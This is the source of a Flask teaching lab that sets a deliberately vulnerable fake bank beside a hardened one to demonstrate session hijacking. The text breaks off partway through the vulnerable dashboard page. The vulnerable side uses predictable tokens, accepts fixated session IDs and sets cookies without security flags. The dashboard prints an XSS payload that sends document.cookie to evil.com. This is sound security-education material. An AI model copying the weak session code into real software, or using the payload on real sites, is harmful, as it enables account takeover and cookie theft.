#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
╔══════════════════════════════════════════════════════════════════╗
║   SESSION HIJACKING DEMO — Local Educational Tool              ║
║   Author  : Karanam Shrivasta                                  ║
║   Purpose : Demonstrate session attacks & defenses             ║
║   WARNING : FOR LOCAL EDUCATIONAL USE ONLY                     ║
╚══════════════════════════════════════════════════════════════════╝
"""
# ── Imports ──────────────────────────────────────────────────────
import os, sys, time, json, uuid, hashlib, hmac, secrets, threading
from datetime import datetime, timedelta
from functools import wraps
from collections import defaultdict

try:
    from flask import (Flask, request, session, redirect, url_for,
                       render_template_string, jsonify, make_response,
                       g)
    from werkzeug.security import generate_password_hash, check_password_hash
    import sqlite3
except ImportError as e:
    print(f"pip install flask werkzeug"); sys.exit(1)

# ── App Factory ──────────────────────────────────────────────────
app = Flask(__name__)
app.secret_key = "SUPER_INSECURE_KEY_FOR_DEMO"   # intentionally weak for vuln app
DB   = os.path.join(os.path.dirname(os.path.abspath(__file__)), 'hijack_demo.db')

# ── Global stores ────────────────────────────────────────────────
# Vulnerable session store: {session_token: {user, ip, ua, created, data}}
VULN_SESSIONS  = {}
# Secure session store:    {session_token: {user, ip, ua, created, data, csrf}}
SECURE_SESSIONS = {}
# Stolen session log
STOLEN_LOG = []
# Attack log (all events)
ATTACK_LOG = []
# Weak predictable counter (session fixation demo)
WEAK_COUNTER = [1000]
_lock = threading.Lock()

# ─────────────────────────────────────────────────────────────────
# DATABASE
# ─────────────────────────────────────────────────────────────────
def get_db():
    if 'db' not in g:
        g.db = sqlite3.connect(DB)
        g.db.row_factory = sqlite3.Row
    return g.db

@app.teardown_appcontext
def close_db(e=None):
    db = g.pop('db', None)
    if db: db.close()

def init_db():
    c = sqlite3.connect(DB)
    c.execute("""CREATE TABLE IF NOT EXISTS users (
        id INTEGER PRIMARY KEY, username TEXT UNIQUE,
        password_hash TEXT, balance REAL DEFAULT 10000.0,
        role TEXT DEFAULT 'user')""")
    c.execute("""CREATE TABLE IF NOT EXISTS transactions (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        user TEXT, action TEXT, amount REAL,
        timestamp TEXT, session_token TEXT)""")
    # Seed demo accounts
    users = [
        ('alice',   'alice123',   15000.0, 'user'),
        ('bob',     'bob456',     8500.0,  'user'),
        ('charlie', 'charlie789', 52000.0, 'vip'),
        ('admin',   'admin@demo', 0.0,     'admin'),
    ]
    for u, p, bal, role in users:
        try:
            c.execute("INSERT INTO users (username,password_hash,balance,role) VALUES (?,?,?,?)",
                      (u, generate_password_hash(p), bal, role))
        except: pass
    c.commit(); c.close()

# ─────────────────────────────────────────────────────────────────
# SESSION HELPERS — VULNERABLE
# ─────────────────────────────────────────────────────────────────
def vuln_create_session(username):
    """Weak: sequential, predictable, no binding."""
    with _lock:
        WEAK_COUNTER[0] += 1
        # Intentionally weak: timestamp + counter (easily guessable)
        token = f"SID_{int(time.time())}_{WEAK_COUNTER[0]}"
    VULN_SESSIONS[token] = {
        'user': username, 'created': time.time(),
        'ip': None, 'ua': None,   # no binding!
        'data': {'login_time': datetime.now().strftime('%H:%M:%S')}
    }
    _log_attack('SESSION_CREATED_WEAK', username, f'Weak token: {token}', 'vuln')
    return token

def vuln_get_session(token):
    """No expiry check, no IP check, no UA check."""
    return VULN_SESSIONS.get(token)

def vuln_delete_session(token):
    VULN_SESSIONS.pop(token, None)

# ─────────────────────────────────────────────────────────────────
# SESSION HELPERS — SECURE
# ─────────────────────────────────────────────────────────────────
SECURE_SESSION_TTL = 300  # 5 min for demo

def secure_create_session(username):
    """Strong: crypto-random, IP+UA bound, CSRF token, expiry."""
    token = secrets.token_hex(32)
    csrf  = secrets.token_hex(16)
    SECURE_SESSIONS[token] = {
        'user': username, 'created': time.time(),
        'ip': request.remote_addr,
        'ua': request.headers.get('User-Agent',''),
        'csrf': csrf,
        'data': {'login_time': datetime.now().strftime('%H:%M:%S')}
    }
    _log_attack('SESSION_CREATED_SECURE', username, f'Secure token (first 8): {token[:8]}…', 'secure')
    return token, csrf

def secure_get_session(token):
    """Validates IP, UA, expiry."""
    s = SECURE_SESSIONS.get(token)
    if not s: return None, 'invalid'
    if time.time() - s['created'] > SECURE_SESSION_TTL:
        SECURE_SESSIONS.pop(token, None)
        return None, 'expired'
    if s['ip'] != request.remote_addr:
        _log_attack('IP_MISMATCH_BLOCKED', s['user'],
                    f"Expected {s['ip']} got {request.remote_addr}", 'secure')
        return None, 'ip_mismatch'
    if s['ua'] != request.headers.get('User-Agent',''):
        _log_attack('UA_MISMATCH_BLOCKED', s['user'], 'User-Agent changed', 'secure')
        return None, 'ua_mismatch'
    return s, 'ok'

def secure_delete_session(token):
    SECURE_SESSIONS.pop(token, None)

# ─────────────────────────────────────────────────────────────────
# ATTACK LOG
# ─────────────────────────────────────────────────────────────────
def _log_attack(event, actor, detail, app_type='vuln'):
    ATTACK_LOG.append({
        'ts':     datetime.now().strftime('%H:%M:%S'),
        'event':  event,
        'actor':  actor,
        'detail': detail,
        'app':    app_type,
    })
    if len(ATTACK_LOG) > 200:
        ATTACK_LOG.pop(0)

# ─────────────────────────────────────────────────────────────────
# CSS / LAYOUT
# ─────────────────────────────────────────────────────────────────
CSS = """
:root{
  --bg:#060b14;--bg2:#0d1526;--bg3:#111e35;--bg4:#172540;
  --red:#ff3b3b;--green:#00ff88;--yellow:#ffd700;--blue:#00aaff;
  --purple:#b347ff;--orange:#ff8c00;--cyan:#00e5ff;
  --text:#e0e8f0;--muted:#5a7a99;--border:#1a2d45;
  --card:#0d1a2e;--radius:10px;
  --font-mono:'Courier New',monospace;
}
*{box-sizing:border-box;margin:0;padding:0}
body{font-family:'Segoe UI',system-ui,sans-serif;background:var(--bg);
  color:var(--text);min-height:100vh;overflow-x:hidden}
a{color:var(--cyan);text-decoration:none}
::-webkit-scrollbar{width:5px;height:5px}
::-webkit-scrollbar-track{background:var(--bg2)}
::-webkit-scrollbar-thumb{background:var(--bg4);border-radius:3px}

/* TOP NAV */
.topnav{background:var(--bg2);border-bottom:1px solid var(--border);
  padding:0 24px;height:54px;display:flex;align-items:center;
  justify-content:space-between;position:sticky;top:0;z-index:100}
.logo{display:flex;align-items:center;gap:10px;font-size:15px;font-weight:700}
.logo-icon{width:32px;height:32px;background:linear-gradient(135deg,var(--red),var(--purple));
  border-radius:8px;display:flex;align-items:center;justify-content:center;font-size:16px}
.navlinks{display:flex;gap:4px}
.navlink{padding:6px 14px;border-radius:6px;font-size:13px;color:var(--muted);transition:.2s}
.navlink:hover,.navlink.active{background:var(--bg3);color:var(--cyan)}
.warn-badge{background:rgba(255,59,59,.15);color:var(--red);border:1px solid rgba(255,59,59,.3);
  padding:3px 10px;border-radius:20px;font-size:11px;font-weight:600}

/* LAYOUT */
.page{padding:24px;max-width:1400px;margin:0 auto}
.grid{display:grid;gap:16px}
.g2{grid-template-columns:1fr 1fr}
.g3{grid-template-columns:1fr 1fr 1fr}
.g12{grid-template-columns:1fr 2fr}
.g21{grid-template-columns:2fr 1fr}

/* CARDS */
.card{background:var(--card);border:1px solid var(--border);border-radius:var(--radius);padding:20px}
.card-red{border-color:rgba(255,59,59,.4);background:rgba(255,59,59,.04)}
.card-green{border-color:rgba(0,255,136,.3);background:rgba(0,255,136,.03)}
.card-blue{border-color:rgba(0,170,255,.3);background:rgba(0,170,255,.03)}
.card-yellow{border-color:rgba(255,215,0,.3);background:rgba(255,215,0,.03)}
.card-purple{border-color:rgba(179,71,255,.3);background:rgba(179,71,255,.03)}
.card-header{display:flex;align-items:center;justify-content:space-between;margin-bottom:14px}
.card-title{font-size:14px;font-weight:600;display:flex;align-items:center;gap:8px}
.section-title{font-size:20px;font-weight:700;margin-bottom:16px;display:flex;align-items:center;gap:10px}

/* LABELS / BADGES */
.badge{display:inline-block;padding:2px 9px;border-radius:20px;font-size:11px;font-weight:600}
.b-red{background:rgba(255,59,59,.2);color:var(--red)}
.b-green{background:rgba(0,255,136,.15);color:var(--green)}
.b-yellow{background:rgba(255,215,0,.15);color:var(--yellow)}
.b-blue{background:rgba(0,170,255,.15);color:var(--blue)}
.b-purple{background:rgba(179,71,255,.15);color:var(--purple)}
.b-cyan{background:rgba(0,229,255,.12);color:var(--cyan)}
.b-muted{background:var(--bg3);color:var(--muted)}

/* TERMINAL / CODE */
.terminal{background:#050a10;border:1px solid var(--border);border-radius:8px;
  padding:16px;font-family:var(--font-mono);font-size:12px;line-height:1.7;
  overflow-x:auto;white-space:pre-wrap;word-break:break-all}
.t-red{color:var(--red)}.t-green{color:var(--green)}.t-yellow{color:var(--yellow)}
.t-blue{color:var(--blue)}.t-cyan{color:var(--cyan)}.t-purple{color:var(--purple)}
.t-muted{color:var(--muted)}.t-white{color:#fff}
.prompt{color:var(--green)}.cmd{color:#fff}.comment{color:var(--muted)}

/* FORMS */
.form-group{margin-bottom:14px}
.form-group label{display:block;font-size:12px;color:var(--muted);margin-bottom:5px;font-weight:500}
.form-control{width:100%;background:var(--bg3);border:1px solid var(--border);
  border-radius:7px;padding:9px 13px;color:var(--text);font-size:13px;outline:none;transition:.2s}
.form-control:focus{border-color:var(--cyan);box-shadow:0 0 0 2px rgba(0,229,255,.1)}
.form-control.mono{font-family:var(--font-mono);font-size:12px;letter-spacing:1px}

/* BUTTONS */
.btn{display:inline-flex;align-items:center;gap:7px;padding:9px 18px;border-radius:7px;
  border:none;cursor:pointer;font-size:13px;font-weight:500;transition:.2s}
.btn:hover{opacity:.85;transform:translateY(-1px)}
.btn-red{background:linear-gradient(135deg,#b91c1c,#7f1d1d);color:#fff}
.btn-green{background:linear-gradient(135deg,#065f46,#064e3b);color:var(--green);border:1px solid rgba(0,255,136,.3)}
.btn-blue{background:linear-gradient(135deg,#1e40af,#1e3a8a);color:#93c5fd}
.btn-yellow{background:linear-gradient(135deg,#92400e,#78350f);color:var(--yellow);border:1px solid rgba(255,215,0,.3)}
.btn-ghost{background:var(--bg3);color:var(--text);border:1px solid var(--border)}
.btn-block{width:100%;justify-content:center}
.btn-sm{padding:6px 12px;font-size:12px}
.btn-group{display:flex;gap:8px;flex-wrap:wrap}

/* ALERTS */
.alert{padding:12px 16px;border-radius:8px;margin-bottom:14px;font-size:13px;
  display:flex;align-items:flex-start;gap:10px;line-height:1.5}
.alert-red{background:rgba(255,59,59,.12);border:1px solid rgba(255,59,59,.3);color:#fca5a5}
.alert-green{background:rgba(0,255,136,.08);border:1px solid rgba(0,255,136,.25);color:var(--green)}
.alert-yellow{background:rgba(255,215,0,.08);border:1px solid rgba(255,215,0,.25);color:var(--yellow)}
.alert-blue{background:rgba(0,170,255,.08);border:1px solid rgba(0,170,255,.25);color:#93c5fd}

/* DIVIDER */
.divider{height:1px;background:var(--border);margin:16px 0}
.vs-divider{display:flex;align-items:center;gap:12px;margin:8px 0}
.vs-divider::before,.vs-divider::after{content:'';flex:1;height:1px;background:var(--border)}
.vs-text{font-size:11px;color:var(--muted);font-weight:700;letter-spacing:2px}

/* LOG VIEWER */
.log-box{background:#050a10;border:1px solid var(--border);border-radius:8px;
  height:240px;overflow-y:auto;padding:12px;font-family:var(--font-mono);font-size:11px}
.log-entry{padding:3px 0;border-bottom:1px solid rgba(26,45,69,.5);line-height:1.5}
.log-ts{color:var(--muted)}.log-evt{font-weight:700}.log-detail{color:var(--text)}
.log-vuln .log-evt{color:var(--red)}.log-secure .log-evt{color:var(--green)}

/* COOKIE DISPLAY */
.cookie-viewer{background:#050a10;border:1px solid var(--border);border-radius:8px;padding:14px;
  font-family:var(--font-mono);font-size:12px;word-break:break-all;line-height:1.8}
.cookie-name{color:var(--yellow)}.cookie-val{color:var(--cyan)}
.cookie-flag{color:var(--green);font-size:10px}.cookie-flag-missing{color:var(--red);font-size:10px}

/* FAKE BROWSER */
.browser{background:var(--bg2);border:1px solid var(--border);border-radius:10px;overflow:hidden}
.browser-bar{background:var(--bg3);padding:8px 14px;display:flex;align-items:center;gap:8px;
  border-bottom:1px solid var(--border)}
.browser-dots{display:flex;gap:5px}
.dot{width:11px;height:11px;border-radius:50%}
.dot-r{background:#ff5f57}.dot-y{background:#febc2e}.dot-g{background:#28c840}
.browser-url{background:var(--bg4);border-radius:5px;padding:4px 12px;font-size:12px;
  color:var(--muted);flex:1;font-family:var(--font-mono)}
.browser-body{padding:20px;min-height:200px}

/* ATTACK ARROW */
.attack-flow{display:flex;align-items:center;gap:0;margin:16px 0}
.flow-node{background:var(--bg3);border:1px solid var(--border);border-radius:8px;
  padding:10px 16px;text-align:center;font-size:12px;flex:1}
.flow-arrow{flex-shrink:0;font-size:20px;padding:0 4px;color:var(--red)}
.flow-node.attacker{border-color:rgba(255,59,59,.4);color:var(--red)}
.flow-node.victim{border-color:rgba(0,170,255,.3);color:var(--blue)}
.flow-node.server{border-color:rgba(0,255,136,.3);color:var(--green)}

/* STEP WIZARD */
.steps{display:flex;gap:0;margin-bottom:20px}
.step{flex:1;padding:10px 6px;text-align:center;font-size:11px;border-bottom:2px solid var(--border);
  cursor:pointer;color:var(--muted);transition:.2s}
.step.active{border-color:var(--red);color:var(--red);font-weight:600}
.step.done{border-color:var(--green);color:var(--green)}

/* TABLE */
table{width:100%;border-collapse:collapse;font-size:12px}
th{padding:8px 10px;text-align:left;color:var(--muted);font-size:10px;
  text-transform:uppercase;letter-spacing:.5px;border-bottom:1px solid var(--border)}
td{padding:8px 10px;border-bottom:1px solid rgba(26,45,69,.4)}
tr:hover td{background:var(--bg3)}

/* SCORE */
.score-bar{height:8px;background:var(--bg3);border-radius:4px;overflow:hidden;margin-top:6px}
.score-fill{height:100%;border-radius:4px;transition:width .5s}

/* MISC */
.text-red{color:var(--red)}.text-green{color:var(--green)}.text-yellow{color:var(--yellow)}
.text-blue{color:var(--blue)}.text-cyan{color:var(--cyan)}.text-muted{color:var(--muted)}
.mono{font-family:var(--font-mono)}
.mt8{margin-top:8px}.mt16{margin-top:16px}.mb8{margin-bottom:8px}.mb16{margin-bottom:16px}
.flex{display:flex}.items-center{align-items:center}.justify-between{justify-content:space-between}
.gap8{gap:8px}.gap16{gap:16px}
.pulse{animation:pulse 2s infinite}
@keyframes pulse{0%,100%{opacity:1}50%{opacity:.4}}
@keyframes slideIn{from{transform:translateY(-8px);opacity:0}to{transform:translateY(0);opacity:1}}
.slide-in{animation:slideIn .3s ease}
@media(max-width:900px){.g2,.g3,.g12,.g21{grid-template-columns:1fr}.page{padding:14px}}
"""

# ─────────────────────────────────────────────────────────────────
# LAYOUT WRAPPER
# ─────────────────────────────────────────────────────────────────
def page(title, body, active=''):
    nav_items = [
        ('/', '🏠 Home', 'home'),
        ('/vuln/login', '🔓 Vulnerable App', 'vuln'),
        ('/secure/login', '🔒 Secure App', 'secure'),
        ('/attacker', '☠️ Attack Console', 'attacker'),
        ('/compare', '⚖️ Comparison', 'compare'),
        ('/learn', '📖 Learn', 'learn'),
    ]
    links = ''.join(
        f'<a href="{u}" class="navlink {"active" if active==k else ""}">{l}</a>'
        for u,l,k in nav_items)
    return render_template_string(f"""<!DOCTYPE html>
<html lang="en"><head>
<meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>{title} — Session Hijack Demo</title>
<style>{CSS}</style></head>
<body>
<nav class="topnav">
  <div class="logo"><div class="logo-icon">☠️</div>
    <span>Session Hijack Demo</span></div>
  <div class="navlinks">{links}</div>
  <div class="warn-badge">⚠️ LOCAL ONLY</div>
</nav>
{body}
<script>
function copyText(txt){{
  navigator.clipboard.writeText(txt).then(()=>{{
    var n=document.createElement('div');
    n.textContent='Copied!';
    n.style.cssText='position:fixed;top:70px;right:24px;background:#065f46;color:#00ff88;padding:8px 16px;border-radius:8px;font-size:13px;z-index:9999;animation:slideIn .3s ease';
    document.body.appendChild(n);setTimeout(()=>n.remove(),2000);
  }});
}}
function autoScroll(id){{var el=document.getElementById(id);if(el)el.scrollTop=el.scrollHeight;}}
document.addEventListener('DOMContentLoaded',()=>{{
  document.querySelectorAll('[data-autoscroll]').forEach(el=>el.scrollTop=el.scrollHeight);
}});
</script>
</body></html>""")


# ─────────────────────────────────────────────────────────────────
# HOME PAGE
# ─────────────────────────────────────────────────────────────────
@app.route('/')
def home():
    body = """
<div class="page">
  <div style="text-align:center;padding:48px 20px 32px">
    <div style="font-size:72px;margin-bottom:16px">☠️</div>
    <h1 style="font-size:36px;font-weight:800;margin-bottom:8px;
      background:linear-gradient(135deg,#ff3b3b,#b347ff,#00aaff);
      -webkit-background-clip:text;-webkit-text-fill-color:transparent">
      Session Hijacking Demo</h1>
    <p style="color:var(--muted);font-size:15px;max-width:560px;margin:0 auto 12px">
      Interactive local lab demonstrating how session hijacking attacks work —
      and how to defend against them.</p>
    <div class="badge b-red" style="font-size:12px;padding:5px 14px">
      ⚠️ FOR LOCAL EDUCATIONAL USE ONLY — Karanam Shrivasta</div>
  </div>

  <div class="grid g3" style="margin-bottom:24px">
    <a href="/vuln/login" style="text-decoration:none">
    <div class="card card-red" style="cursor:pointer;transition:.2s" onmouseover="this.style.transform='translateY(-3px)'" onmouseout="this.style.transform=''">
      <div style="font-size:32px;margin-bottom:10px">🔓</div>
      <div style="font-size:16px;font-weight:700;color:var(--red);margin-bottom:6px">Vulnerable App</div>
      <div style="font-size:12px;color:var(--muted);line-height:1.6">
        Fake banking app with <strong style="color:var(--text)">intentionally weak</strong>
        session management. Predictable tokens, no IP binding, no expiry.
      </div>
      <div class="mt16 btn btn-red btn-sm">Enter Vulnerable App →</div>
    </div></a>

    <a href="/attacker" style="text-decoration:none">
    <div class="card card-purple" style="cursor:pointer;transition:.2s" onmouseover="this.style.transform='translateY(-3px)'" onmouseout="this.style.transform=''">
      <div style="font-size:32px;margin-bottom:10px">☠️</div>
      <div style="font-size:16px;font-weight:700;color:var(--purple);margin-bottom:6px">Attack Console</div>
      <div style="font-size:12px;color:var(--muted);line-height:1.6">
        Simulate <strong style="color:var(--text)">session theft</strong>, token replay,
        brute-force guessing, fixation, and XSS cookie theft in real time.
      </div>
      <div class="mt16 btn btn-sm" style="background:rgba(179,71,255,.2);color:var(--purple);border:1px solid rgba(179,71,255,.3)">Open Attack Console →</div>
    </div></a>

    <a href="/secure/login" style="text-decoration:none">
    <div class="card card-green" style="cursor:pointer;transition:.2s" onmouseover="this.style.transform='translateY(-3px)'" onmouseout="this.style.transform=''">
      <div style="font-size:32px;margin-bottom:10px">🔒</div>
      <div style="font-size:16px;font-weight:700;color:var(--green);margin-bottom:6px">Secure App</div>
      <div style="font-size:12px;color:var(--muted);line-height:1.6">
        Same app rebuilt with <strong style="color:var(--text)">proper defenses</strong>:
        crypto-random tokens, IP+UA binding, HTTPOnly, SameSite, CSRF, rotation.
      </div>
      <div class="mt16 btn btn-green btn-sm">Enter Secure App →</div>
    </div></a>
  </div>

  <!-- Attack Types Grid -->
  <div class="section-title">💥 Attack Vectors Demonstrated</div>
  <div class="grid g3" style="margin-bottom:24px">
""" + "".join(f"""
    <div class="card">
      <div style="font-size:24px;margin-bottom:8px">{icon}</div>
      <div style="font-size:13px;font-weight:600;color:{color};margin-bottom:4px">{name}</div>
      <div style="font-size:12px;color:var(--muted);line-height:1.5">{desc}</div>
    </div>""" for icon,name,color,desc in [
        ("🎰","Session Prediction","#ff3b3b","Weak sequential/timestamp-based session IDs can be guessed by brute force."),
        ("📌","Session Fixation","#ffd700","Attacker pre-sets a known session ID before victim logs in."),
        ("🍪","Cookie Theft via XSS","#b347ff","Injected JavaScript reads document.cookie and exfiltrates the session token."),
        ("🔁","Token Replay","#ff8c00","Stolen token replayed from a different IP/browser — no binding check."),
        ("🕵️","Network Sniffing","#00aaff","Session token sent over HTTP (no Secure flag) visible in plaintext."),
        ("🔓","Missing HTTPOnly","#ff3b3b","Cookie readable by JS — any XSS payload can steal it instantly."),
    ]) + """
  </div>

  <!-- Defense Grid -->
  <div class="section-title">🛡️ Defenses Demonstrated</div>
  <div class="grid g3" style="margin-bottom:24px">
""" + "".join(f"""
    <div class="card card-green">
      <div style="font-size:22px;margin-bottom:6px">{icon}</div>
      <div style="font-size:13px;font-weight:600;color:var(--green);margin-bottom:4px">{name}</div>
      <div style="font-size:12px;color:var(--muted);line-height:1.5">{desc}</div>
    </div>""" for icon,name,desc in [
        ("🎲","Cryptographic Randomness","secrets.token_hex(32) — 256-bit unpredictable session tokens."),
        ("📍","IP + User-Agent Binding","Session invalidated if request IP or browser UA changes."),
        ("⏰","Session Expiry","Tokens auto-expire after 5 minutes of inactivity."),
        ("🔄","Token Rotation","New token issued on every login; old token immediately invalidated."),
        ("🚩","HTTPOnly + Secure + SameSite","Cookie flags block JS access, sniffing, and CSRF."),
        ("🔑","CSRF Tokens","Per-session CSRF token validates all state-changing requests."),
    ]) + """
  </div>

  <div class="alert alert-yellow">
    <span>⚠️</span>
    <span><strong>Disclaimer:</strong> This tool runs entirely on localhost and creates no real network traffic.
    All attacks are simulated within a single process for educational purposes only.
    Do not replicate these techniques against systems you don't own.
    Built by <strong>Karanam Shrivasta</strong> for cybersecurity education.</span>
  </div>
</div>"""
    return page('Home', body, 'home')

# ─────────────────────────────────────────────────────────────────
# VULNERABLE APP — LOGIN
# ─────────────────────────────────────────────────────────────────
@app.route('/vuln/login', methods=['GET','POST'])
def vuln_login():
    error = ''
    fixation_token = request.args.get('sid', '')  # session fixation demo

    if request.method == 'POST':
        username = request.form.get('username','').strip()
        password = request.form.get('password','')
        db = get_db()
        user = db.execute("SELECT * FROM users WHERE username=?", (username,)).fetchone()
        if user and check_password_hash(user['password_hash'], password):
            # VULNERABLE: reuse attacker-supplied token (fixation!)
            forced_sid = request.form.get('forced_sid','').strip()
            if forced_sid:
                token = forced_sid
                VULN_SESSIONS[token] = {
                    'user': username, 'created': time.time(),
                    'ip': None, 'ua': None,
                    'data': {'login_time': datetime.now().strftime('%H:%M:%S'),
                             'fixated': True}
                }
                _log_attack('SESSION_FIXATION_EXPLOITED', username,
                            f'Attacker-supplied token accepted: {token}', 'vuln')
            else:
                token = vuln_create_session(username)

            resp = make_response(redirect('/vuln/dashboard'))
            # VULNERABLE cookie: no HttpOnly, no Secure, no SameSite
            resp.set_cookie('VULN_SID', token,
                            httponly=False, secure=False, samesite=None)
            _log_attack('LOGIN_SUCCESS', username, f'Token: {token}', 'vuln')
            return resp
        else:
            error = 'Invalid credentials'
            _log_attack('LOGIN_FAIL', username, 'Bad credentials', 'vuln')

    # Build fixation warning if sid param present
    fixation_block = ''
    if fixation_token:
        fixation_block = f"""
        <div class="alert alert-red">
          <span>☠️</span>
          <div><strong>Session Fixation Attack Active!</strong><br>
          Attacker pre-set session ID: <code class="mono">{fixation_token}</code><br>
          If you log in, the attacker already knows your session token.</div>
        </div>"""

    body = f"""
<div class="page" style="max-width:480px">
  <div style="margin-bottom:20px">
    <a href="/" class="text-muted" style="font-size:13px">← Back</a>
  </div>

  <div class="browser">
    <div class="browser-bar">
      <div class="browser-dots"><div class="dot dot-r"></div><div class="dot dot-y"></div><div class="dot dot-g"></div></div>
      <div class="browser-url">http://vulnbank.local/login</div>
    </div>
    <div class="browser-body">
      <div style="text-align:center;margin-bottom:20px">
        <div style="font-size:36px">🏦</div>
        <div style="font-size:18px;font-weight:700">VulnBank</div>
        <div class="badge b-red" style="margin-top:4px">⚠️ Vulnerable Session Management</div>
      </div>
      {fixation_block}
      {'<div class="alert alert-red"><span>❌</span>'+error+'</div>' if error else ''}
      <form method="POST">
        {'<input type="hidden" name="forced_sid" value="'+fixation_token+'">' if fixation_token else ''}
        <div class="form-group">
          <label>Username</label>
          <input name="username" class="form-control" placeholder="alice, bob, charlie…" autofocus>
        </div>
        <div class="form-group">
          <label>Password</label>
          <input name="password" type="password" class="form-control" placeholder="Password">
        </div>
        <button class="btn btn-red btn-block">🔓 Sign In</button>
      </form>
      <div class="divider"></div>
      <div style="font-size:11px;color:var(--muted);text-align:center">
        Demo accounts: alice/alice123 · bob/bob456 · charlie/charlie789
      </div>
    </div>
  </div>

  <div class="card card-red mt16">
    <div class="card-title">🔍 Vulnerabilities in this Login</div>
    <div style="margin-top:10px;display:flex;flex-direction:column;gap:8px;font-size:12px">
      <div>❌ <strong>Cookie: no HttpOnly</strong> — JS can read <code>document.cookie</code></div>
      <div>❌ <strong>Cookie: no Secure flag</strong> — Sent over plain HTTP</div>
      <div>❌ <strong>Cookie: no SameSite</strong> — Vulnerable to CSRF</div>
      <div>❌ <strong>Predictable session ID</strong> — Timestamp + counter format</div>
      <div>❌ <strong>Accepts forced SID</strong> — Session fixation possible</div>
      <div>❌ <strong>No token rotation</strong> — Same token after re-login</div>
    </div>
  </div>
</div>"""
    return page('Vulnerable Login', body, 'vuln')

# ─────────────────────────────────────────────────────────────────
# VULNERABLE APP — DASHBOARD
# ─────────────────────────────────────────────────────────────────
@app.route('/vuln/dashboard')
def vuln_dashboard():
    token = request.cookies.get('VULN_SID','')
    sess  = vuln_get_session(token)
    if not sess:
        return redirect('/vuln/login')

    username = sess['user']
    db   = get_db()
    user = db.execute("SELECT * FROM users WHERE username=?", (username,)).fetchone()
    txns = db.execute("SELECT * FROM transactions WHERE user=? ORDER BY id DESC LIMIT 5",
                      (username,)).fetchall()

    # Cookie inspection data
    cookie_analysis = [
        ('VULN_SID', token[:20]+'…', False, False, False),
    ]
    cookie_rows = ''
    for name, val, httponly, secure, samesite in cookie_analysis:
        cookie_rows += f"""
        <div style="margin-bottom:8px;padding:10px;background:#050a10;border-radius:6px">
          <div style="margin-bottom:4px">
            <span class="cookie-name">{name}</span>=<span class="cookie-val">{val}</span>
          </div>
          <div style="display:flex;gap:8px;flex-wrap:wrap">
            <span class="{'cookie-flag' if httponly else 'cookie-flag-missing'}">
              {'✅' if httponly else '❌'} HttpOnly</span>
            <span class="{'cookie-flag' if secure else 'cookie-flag-missing'}">
              {'✅' if secure else '❌'} Secure</span>
            <span class="{'cookie-flag' if samesite else 'cookie-flag-missing'}">
              {'✅' if samesite else '❌'} SameSite</span>
          </div>
        </div>"""

    txn_rows = ''.join(f"""<tr><td>{t['timestamp'][:16]}</td>
        <td>{t['action']}</td>
        <td style="color:var(--green)">₹{t['amount']:,.2f}</td></tr>""" for t in txns) or \
        '<tr><td colspan="3" style="color:var(--muted);text-align:center">No transactions</td></tr>'

    fixated = sess.get('data',{}).get('fixated', False)

    body = f"""
<div class="page">
  <div class="flex items-center justify-between mb16">
    <div>
      <a href="/" class="text-muted" style="font-size:13px">← Home</a>
      <span style="color:var(--muted);margin:0 8px">/</span>
      <span style="font-size:13px">VulnBank Dashboard</span>
    </div>
    <a href="/vuln/logout" class="btn btn-ghost btn-sm">Logout</a>
  </div>

  {'<div class="alert alert-red"><span>☠️</span><strong>FIXATION ALERT:</strong> This session was created with an attacker-supplied token! The attacker can access this account.</div>' if fixated else ''}

  <div class="grid g2" style="margin-bottom:16px">
    <div class="browser">
      <div class="browser-bar">
        <div class="browser-dots"><div class="dot dot-r"></div><div class="dot dot-y"></div><div class="dot dot-g"></div></div>
        <div class="browser-url">http://vulnbank.local/dashboard</div>
      </div>
      <div class="browser-body">
        <div style="display:flex;align-items:center;gap:12px;margin-bottom:16px">
          <div style="width:44px;height:44px;border-radius:50%;background:linear-gradient(135deg,var(--red),var(--purple));
            display:flex;align-items:center;justify-content:center;font-size:20px;font-weight:700">
            {username[0].upper()}</div>
          <div>
            <div style="font-weight:600">Welcome, {username}!</div>
            <div class="badge b-red" style="margin-top:2px">🔓 Insecure Session</div>
          </div>
        </div>
        <div style="background:var(--bg3);border-radius:8px;padding:16px;margin-bottom:14px;text-align:center">
          <div style="font-size:12px;color:var(--muted);margin-bottom:4px">Account Balance</div>
          <div style="font-size:28px;font-weight:700;color:var(--yellow)">
            ₹{user['balance']:,.2f}</div>
        </div>
        <div style="font-size:11px;color:var(--muted);margin-bottom:4px">Session Token (visible to JS!):</div>
        <div class="terminal" style="padding:8px;font-size:11px;cursor:pointer"
             onclick="copyText('{token}')" title="Click to copy">
          <span class="t-yellow">document.cookie</span> =
          <span class="t-red">"{token}"</span>
          <span class="t-muted"> ← anyone can read this!</span>
        </div>
        <div style="font-size:10px;color:var(--red);margin-top:6px">
          ⚠️ XSS payload: &lt;script&gt;fetch('http://evil.com?c='+document.cookie)&lt;/script&gt;
        </div>
      </div>
    </div>

    <div style="display:flex;flex-direction:column;gap:16px">
      <div class="card card-red">
        <div class="card-title">🍪 Cookie Security Analysis</div>
        <div class="mt8">{cookie_rows}</div>
        <div class="alert alert-red mt8" style="font-size:11px">
          <span>☠️</span> This cookie can be stolen by any JavaScript on the page!
        </div>
      </div>
      <div class="card card-yellow">
        <div class="card-title">🎰 Session Token Analysis</div>
        <div class="mt8 terminal" style="padding:10px">
<span class="t-muted">Token format:</span>
<span class="t-red">SID_&lt;timestamp&gt;_&lt;counter&gt;</span>

<span class="t-muted">Example:</span> <span class="t-yellow">{token}</span>

<span class="t-muted">Entropy:</span> <span class="t-red">~LOW (predictable!)</span>
<span class="t-muted">Pattern:</span> <span class="t-red">Timestamp + sequential counter</span>
<span class="t-muted">Guessable:</span> <span class="t-red">YES — brute-forceable</span>
        </div>
      </div>
    </div>
  </div>

  <div class="grid g2">
    <div class="card">
      <div class="card-title">💸 Recent Transactions</div>
      <div class="mt8"><table>
        <tr><th>Time</th><th>Action</th><th>Amount</th></tr>
        {txn_rows}
      </table></div>
      <form method="POST" action="/vuln/transfer" class="mt16">
        <div style="display:flex;gap:8px">
          <input name="to" class="form-control" placeholder="Recipient" style="flex:1">
          <input name="amount" type="number" class="form-control" placeholder="Amount" style="width:110px">
          <button class="btn btn-red">Send</button>
        </div>
      </form>
    </div>
    <div class="card card-red">
      <div class="card-title">⚡ Attack This Session</div>
      <div style="font-size:12px;color:var(--muted);margin:8px 0">
        Use the Attack Console to exploit this live session:
      </div>
